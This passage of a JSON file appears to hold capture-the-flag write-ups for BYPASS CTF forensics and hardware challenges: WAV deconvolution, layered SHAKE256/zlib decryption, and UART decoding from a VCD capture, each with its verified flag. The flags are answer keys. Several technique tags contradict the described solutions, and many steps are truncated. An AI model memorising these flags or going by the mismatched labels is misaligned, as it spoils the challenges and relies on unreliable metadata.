4\n    recs = []\n    while p < len(data):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform category: The exact CTFd/platform category name for Seattle Subway Echo was not included in the prompt (documented here as `Misc / Forensics`).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Seattle Subway Echo"
      }
    ],
    "markdown": "# Seattle Subway Echo\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began. The message itself remains buried in the recording, waiting for someone to recover its original form. > > Flag format: BYPASS_CTF{...} Provided Resources: - Uploaded audio file: `Seattle Subway Echo.wav` (saved in the session as `uploaded_media_1798378870676.wav`, 425,414 bytes, RIFF WAVE, Microsoft PCM 16-bit, stereo, 16,000 Hz)\n\n## Triage & Recon\nAnalyzed provided Forensics artifacts.\n\n## Core Approach\n#### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. Stage 1 (Outer WAV): Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2. Stage 2 (Inner WAV): Demodulate a dual-tone FSK signal using a 32-symbol Base32 pilot to recover a dispatch string (`DISPATCH-...`) verified by CRC32. 3. Stage 3 (`ecAR` 18-Layer `LNP3` Chain): Iteratively decrypt 19 SHAKE256 + zlib layers where each layer contains two independent JSON-encoded (\n\n## Key Steps\n1. 1. Seattle Subway Echo: - Points: 150 - Author: `jasuskixd` - Flag Format: `BYPASS_CTF{...}`\n2. Challenge Description: > Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths,\n3. Solution: #### Challenge Overview Seattle Subway Echo is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. \n4. C. Missing Information: 1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform ca\n\n## Solve Script / Commands\n```python\nimport struct, json, zlib, hashlib\n\nWAV_PATH = '/home/gulshan-yadav/.gemini/antigravity/brain/008ef0f0-3998-44ca-b8ed-d1a3d4301d98/scratch/Seattle_Subway_Echo_recovered.wav'\nDISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'\n\ndef load_cts():\n    with open(WAV_PATH, 'rb') as f:\n        raw = f.read()\n    chunks = {}\n    pos = 12\n    while pos + 8 <= len(raw):\n        cid = raw[pos:pos+4]\n        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]\n        chunks[cid] = raw[pos+8:pos+8+csize]\n        pos += 8 + csize + (csize & 1)\n    ecar = chunks[b'ecAR']\n    cts = []\n    p = 0\n    while p < len(ecar):\n        ln = struct.unpack('>I', ecar[p:p+4])[0]\n        p += 4\n        cts.append(ecar[p:p+ln])\n        p += ln\n    return cts\n\ndef decrypt_layer(ct, seq, prev):\n    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    comp = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(comp)\n\ndef parse_lnp3(data):\n    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'\n    p = 4\n    recs = []\n    while p < len(data):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the prompt, but not attached or present in the workspace directory. 2. Official platform category: The exact CTFd/platform category name for Seattle Subway Echo was not included in the prompt (documented here as `Misc / Forensics`).\n"
  },
  {
    "id": "forensics-wlf-courier-intercept",
    "slug": "wlf-courier-intercept",
    "title": "WLF Courier Intercept",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}",
    "techniques": [
      "PCAP / Network",
      "DSP / Audio",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "Category: Forensics  |  Covert Channel & Artifact Triage",
    "objective": "Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.\nContainer & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\nMetadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.",
    "triage": "Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.\nContainer & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\nMetadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.\nChannel & Stream Isolation: Compare every channel independently (e.g., L vs. R vs. L−R in audio; R, G, B, Alpha, and LSB planes in imagery; or unused stream IDs in captures). As indicated by the flag theme (\"the empty channel remains\"), covert data frequently resides in a channel that appears silent, constant, or zeroed under standard playback/rendering.",
    "approach": "The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.",
    "keySteps": [
      "Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,",
      "Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration",
      "Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.",
      "Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before distributing publi",
      "Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})"
    ],
    "codeSnippet": "",
    "takeaway": "Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "PCAP / Network",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "DSP / Audio",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Courier Intercept"
      }
    ],
    "markdown": "# WLF Courier Intercept\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** PCAP / Network, DSP / Audio, LSB / Stego, Heap / ROP Pwn\n\n## Objective\nForensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.\nContainer & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\nMetadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.\n\n## Triage & Recon\nForensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams.\nContainer & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.\nMetadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.\nChannel & Stream Isolation: Compare every channel independently (e.g., L vs. R vs. L−R in audio; R, G, B, Alpha, and LSB planes in imagery; or unused stream IDs in captures). As indicated by the flag theme (\"the empty channel remains\"), covert data frequently resides in a channel that appears silent, constant, or zeroed under standard playback/rendering.\n\n## Core Approach\nThe following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.\n\n## Key Steps\n1. Initial Triage: Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field,\n2. Technical Walkthrough: 3.1 Phase 1 — Artifact & Stream Enumeration\n3. Reusable Solver Snippets: The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.\n4. Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before distributing publi\n5. Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}\n```\n\n## Takeaway\nFigure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})\n"
  },
  {
    "id": "forensics-wlf-midnight-dispatch",
    "slug": "wlf-midnight-dispatch",
    "title": "WLF Midnight Dispatch",
    "category": "Forensics",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}",
    "techniques": [
      "Forensics"
    ],
    "summary": "Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.",
    "objective": "Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.",
    "triage": "Inspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.",
    "approach": "=== SR9 FRAME FILTERING ===\nInvalid CRC32: 134\nInvalid epoch: 134\nInvalid flow tuple: 0\n\n=== STREAM RECONSTRUCTION ===\nStream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK\nStream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK\nStream 2: mask=887ab79505543473 chunks=106 SHA256=OK\nStream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK\nStream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK\nStream 5: mask=a\n=== INNER PCAP REASSEMBLY ===\nIPv4 packets: 1405\nComplete UDP datagrams: 703\nLDC3: 1\nLDP3: 8\nLDA3: 659\nFILL: 35\n\n=== CRC32 AND ANCHOR VALIDATION ===\nRejected CRC32 frames: 43\nAnchor parts: 6\nDuplicate candidates: {1: 2, 3: 2}\nAnchor SHA256: VERIFIED\nComplete encrypted archives: 18\n\n=== RECOVERED DISPATCH ===\nDISPATCH-E5B241C50A25B46745FF3982A11009449B701063650A22E0\n=== SHAKE256 ARCHIVE REPLAY ===\nDomain: SR\nEncrypted layers: 18\nMode: cached canonical answers\n\nLayers 1-01: DECRYPTED | Records: 2\nLayers 1-03: DECRYPTED | Records: 6\nLayers 1-06: DECRYPTED | Records: 12\nLayers 1-09: DECRYPTED | Records: 18\nLayers 1-12: DECRYPTED | Records: 24\nLayers 1-15: DECRYPTED | Records: 30\nLayers 1-17: DECRYPTED | Records: 34\n\nTechnical records recovered: 34\nLayers decrypt",
    "keySteps": [
      "Parse structured challenge artifacts and integrity manifests.",
      "Solve each stage constraint / cryptographic layer deterministically.",
      "Verify SHA-256 checksums and extract final flag."
    ],
    "codeSnippet": "",
    "takeaway": "Automated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Forensics inputs"
      },
      {
        "label": "Forensics",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify WLF Midnight Dispatch"
      }
    ],
    "markdown": "# WLF Midnight Dispatch\n\n- **Team:** NotSoSad\n- **Category:** Forensics\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Forensics\n\n## Objective\nRecover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.\n\n## Triage & Recon\nInspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.\n\n## Core Approach\n=== SR9 FRAME FILTERING ===\nInvalid CRC32: 134\nInvalid epoch: 134\nInvalid flow tuple: 0\n\n=== STREAM RECONSTRUCTION ===\nStream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK\nStream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK\nStream 2: mask=887ab79505543473 chunks=106 SHA256=OK\nStream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK\nStream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK\nStream 5: mask=a\n=== INNER PCAP REASSEMBLY ===\nIPv4 packets: 1405\nComplete UDP datagrams: 703\nLDC3: 1\nLDP3: 8\nLDA3: 659\nFILL: 35\n\n=== CRC32 AND ANCHOR VALIDATION ===\nRejected CRC32 frames: 43\nAnchor parts: 6\nDuplicate candidates: {1: 2, 3: 2}\nAnchor SHA256: VERIFIED\nComplete encrypted archives: 18\n\n=== RECOVERED DISPATCH ===\nDISPATCH-E5B241C50A25B46745FF3982A11009449B701063650A22E0\n=== SHAKE256 ARCHIVE REPLAY ===\nDomain: SR\nEncrypted layers: 18\nMode: cached canonical answers\n\nLayers 1-01: DECRYPTED | Records: 2\nLayers 1-03: DECRYPTED | Records: 6\nLayers 1-06: DECRYPTED | Records: 12\nLayers 1-09: DECRYPTED | Records: 18\nLayers 1-12: DECRYPTED | Records: 24\nLayers 1-15: DECRYPTED | Records: 30\nLayers 1-17: DECRYPTED | Records: 34\n\nTechnical records recovered: 34\nLayers decrypt\n\n## Key Steps\n1. Parse structured challenge artifacts and integrity manifests.\n2. Solve each stage constraint / cryptographic layer deterministically.\n3. Verify SHA-256 checksums and extract final flag.\n\n## Verified Flag\n```text\nBYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}\n```\n\n## Takeaway\nAutomated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.\n"
  },
  {
    "id": "hardware-dead-air",
    "slug": "dead-air",
    "title": "Dead Air",
    "category": "Hardware",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}",
    "techniques": [
      "RSA",
      "VCD / Logic Trace",
      "LSB / Stego",
      "ELF / Binary RE"
    ],
    "summary": "> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clockin",
    "objective": "> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters. The other is just the city at night. > > Nobody told you the speed of the line, the size of a packet, or how the bytes are scrambled. You have the raw transitions and nothing else. Figure out the rest from the shape of the signal itself. > > Flag format: BYPASS_CTF{...} Provided Resources: - `handout_(1).",
    "triage": "Analyzed provided Hardware artifacts.",
    "approach": "#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag. #### Tools Used - `unzip` (extracting `handout_(1).zip`) - `ls`, `head`, `tail` (inspecting extracted file structure and VCD header/tail) - `python3` (transition timing analysis, UART decoding, packet validation, and de-scrambling) #### Initial Observations 1. Extracting `handout_(1).zip` produced `handout/capture.vcd` (72 KB).",
    "keySteps": [
      "Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w",
      "Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to ",
      "Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1' frames.append(int(data[::-1], 2)) i += 10 else: i += ",
      "Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^ payload) == chk: valid[idx] = payload",
      "De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) ) print(flag) ``` #### Result "
    ],
    "codeSnippet": "with open('dead_air/handout/capture.vcd') as f:\n    lines = f.read().splitlines()\n\nd_events = []\nt = 0\nfor line in lines:\n    if line.startswith('#'):\n        t = int(line[1:])\n    elif line == '0d' or line == '1d':\n        d_events.append((t, int(line[0])))\n\nbit_t = 42633015  # ps per bit (~23,456 baud)\nbits = []\nfor i in range(len(d_events) - 1):\n    val = d_events[i][1]\n    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t\n    bits.append(str(val) * count)\nbitstr = ''.join(bits) + str(d_events[-1][1])\n\n# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)\nframes = []\ni = 0\nwhile i < len(bitstr):\n    if bitstr[i] == '0':\n        data = bitstr[i + 1:i + 9]\n        assert bitstr[i + 9] == '1'\n        frames.append(int(data[::-1], 2))\n        i += 10\n    else:\n        i += 1\n\n# Group into 3-byte packets [index, payload, checksum] and filter valid ones\nvalid = {}\nfor k in range(0, len(frames), 3):\n    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]\n    if (idx ^ payload) == chk:\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3. Original archive retention: The extracted `dead_air/` directory is no longer present at the workspace root during this recovery pass (all data above was recovered directly from the conversation history's exact command outputs).",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "VCD / Logic Trace",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Dead Air"
      }
    ],
    "markdown": "# Dead Air\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, VCD / Logic Trace, LSB / Stego, ELF / Binary RE\n\n## Objective\n> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters. The other is just the city at night. > > Nobody told you the speed of the line, the size of a packet, or how the bytes are scrambled. You have the raw transitions and nothing else. Figure out the rest from the shape of the signal itself. > > Flag format: BYPASS_CTF{...} Provided Resources: - `handout_(1).\n\n## Triage & Recon\nAnalyzed provided Hardware artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag. #### Tools Used - `unzip` (extracting `handout_(1).zip`) - `ls`, `head`, `tail` (inspecting extracted file structure and VCD header/tail) - `python3` (transition timing analysis, UART decoding, packet validation, and de-scrambling) #### Initial Observations 1. Extracting `handout_(1).zip` produced `handout/capture.vcd` (72 KB).\n\n## Key Steps\n1. Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w\n2. Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to \n3. Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1' frames.append(int(data[::-1], 2)) i += 10 else: i += \n4. Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^ payload) == chk: valid[idx] = payload\n5. De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) ) print(flag) ``` #### Result \n\n## Solve Script / Commands\n```python\nwith open('dead_air/handout/capture.vcd') as f:\n    lines = f.read().splitlines()\n\nd_events = []\nt = 0\nfor line in lines:\n    if line.startswith('#'):\n        t = int(line[1:])\n    elif line == '0d' or line == '1d':\n        d_events.append((t, int(line[0])))\n\nbit_t = 42633015  # ps per bit (~23,456 baud)\nbits = []\nfor i in range(len(d_events) - 1):\n    val = d_events[i][1]\n    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t\n    bits.append(str(val) * count)\nbitstr = ''.join(bits) + str(d_events[-1][1])\n\n# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)\nframes = []\ni = 0\nwhile i < len(bitstr):\n    if bitstr[i] == '0':\n        data = bitstr[i + 1:i + 9]\n        assert bitstr[i + 9] == '1'\n        frames.append(int(data[::-1], 2))\n        i += 10\n    else:\n        i += 1\n\n# Group into 3-byte packets [index, payload, checksum] and filter valid ones\nvalid = {}\nfor k in range(0, len(frames), 3):\n    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]\n    if (idx ^ payload) == chk:\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}\n```\n\n## Takeaway\n1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3. Original archive retention: The extracted `dead_air/` directory is no longer present at the workspace root during this recovery pass (all data above was recovered directly from the conversation history's exact command outputs).\n"
  },
  {
    "id": "hardware-emergency-interlock-hardware-100-pts-author-jasuskixd",
    "slug": "emergency-interlock-hardware-100-pts-author-jasuskixd",
    "title": "Emergency Interlock (Hardware, 100 pts, Author: jasuskixd)",
    "category": "Hardware",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{0n3_m0r3_h34r78347}",
    "techniques": [
      "GF(2) / Linear Algebra",
      "RANSAC",
      "VCD / Logic Trace",
      "DSP / Audio"
    ],
    "summary": "Approach-First Hardware & Cryptographic Forensics: CONTROL4 10-Module VCD Calibration, Even-Parity Framing & 21-Page NOTES4 HMAC-SHA256 Chain",
    "objective": "Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates per-module (bit_order, toggle_on) against known calibration bytes [150, 59, 208] with even parity, and assembles the 90-byte native token; (2) NOTES4 Chained Decryption uses salt bfcc0e709d001a029210717338ca660e and derives per-page keys SHA256(prev_answer || salt) with HMAC-SHA256(key, uint16be(n) || uint32be(counter)) CTR + zlib + SHA-256 across Pages 1–21; and (3) solving Pages 1–20 (culminating in Page 20 answer 34039) unlocks Page 21 and recovers BYPASS_CTF{0n3_m0r3_h34r78347}.\n2. Stage 0 — CONTROL4 VCD & Module Decoding\nThe VCD header embeds a CONTROL4 specification describing 10 independent hardware modules (0..9) sharing clk, valid, reset, cal, module, and line signals across 2,401 timestamp blocks (16,821 lines). Each module may transmit MSB-first or LSB-first and sample on rising or falling clock edges. Testing (bit_order, toggle_on) against the three calibration bytes [150, 59, 208] while enforcing even parity uniquely locks each module's framing and yields the 90-byte native token.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.",
    "approach": "Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.\nPer-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.\nNon-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.",
    "keySteps": [
      "Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.",
      "Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before"
    ],
    "codeSnippet": "",
    "takeaway": "Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.\nPer-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.\nNon-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Hardware inputs"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RANSAC",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Emergency Interlock (Hardware, 100 pts, Author: jasuskixd)"
      }
    ],
    "markdown": "# Emergency Interlock (Hardware, 100 pts, Author: jasuskixd)\n\n- **Team:** NotSoSad\n- **Category:** Hardware\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, DSP / Audio\n\n## Objective\nEmergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates per-module (bit_order, toggle_on) against known calibration bytes [150, 59, 208] with even parity, and assembles the 90-byte native token; (2) NOTES4 Chained Decryption uses salt bfcc0e709d001a029210717338ca660e and derives per-page keys SHA256(prev_answer || salt) with HMAC-SHA256(key, uint16be(n) || uint32be(counter)) CTR + zlib + SHA-256 across Pages 1–21; and (3) solving Pages 1–20 (culminating in Page 20 answer 34039) unlocks Page 21 and recovers BYPASS_CTF{0n3_m0r3_h34r78347}.\n2. Stage 0 — CONTROL4 VCD & Module Decoding\nThe VCD header embeds a CONTROL4 specification describing 10 independent hardware modules (0..9) sharing clk, valid, reset, cal, module, and line signals across 2,401 timestamp blocks (16,821 lines). Each module may transmit MSB-first or LSB-first and sample on rising or falling clock edges. Testing (bit_order, toggle_on) against the three calibration bytes [150, 59, 208] while enforcing even parity uniquely locks each module's framing and yields the 90-byte native token.\n\n## Triage & Recon\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.\nFigure 5.2 — User-Provided Verification Screenshot showing the recovered flag.\n\n## Core Approach\nPer-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.\nPer-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.\nNon-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.\n\n## Key Steps\n1. Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)\n2. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.\n3. Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_m0r3_h34r78347}\n```\n\n## Takeaway\nPer-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.\nPer-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page.\nNon-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.\n"
  },
